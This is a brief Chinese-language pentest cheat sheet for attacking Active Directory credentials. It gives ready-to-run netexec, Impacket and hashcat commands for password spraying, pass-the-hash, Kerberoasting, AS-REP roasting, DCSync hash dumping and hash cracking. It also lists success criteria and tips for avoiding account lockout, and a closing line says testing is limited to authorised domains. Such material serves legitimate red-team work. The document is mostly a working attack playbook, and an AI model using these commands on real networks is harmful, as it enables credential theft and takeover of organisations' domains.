# 凭据攻击

## 入口

先分凭据形态：明文、NTLM hash、Kerberos 票据。

## 命令

| 目标 | 命令 |
|---|---|
| 明文喷洒 | `netexec smb RANGE -u users.txt -p pass.txt --continue-on-success` |
| NTLM PtH | `netexec smb TARGET -u USER -H HASH` |
| Kerberoast | `GetUserSPNs.py DOMAIN/USER:PASS -dc-ip DC -request` |
| AS-REP | `GetNPUsers.py DOMAIN/ -dc-ip DC -no-pass -usersfile users.txt` |
| DCSync | `secretsdump.py DOMAIN/USER:PASS@DC -just-dc` |
| 破解 NTLM | `hashcat -m 1000 hash.txt rockyou.txt` |
| 破解 Kerberoast | `hashcat -m 13100 hash.txt rockyou.txt` |
| 破解 AS-REP | `hashcat -m 18200 hash.txt rockyou.txt` |

## 判据

| 判据 | 通过标准 |
|---|---|
| 凭据有效 | 认证返回成功 |
| Hash 可破解 | hashcat 出明文 |
| 票据可用 | 导入后可访问资源 |

## 产出

有效凭据清单 + 破解结果 + 访问验证。

## 失败模式

| 现象 | 原因 | 处理 |
|---|---|---|
| 全部锁定 | 域策略 | 降速或换账号 |
| 破解慢 | 字典小 | 换规则字典 |

## 边界

只在授权域内测试。不锁定真实账号。
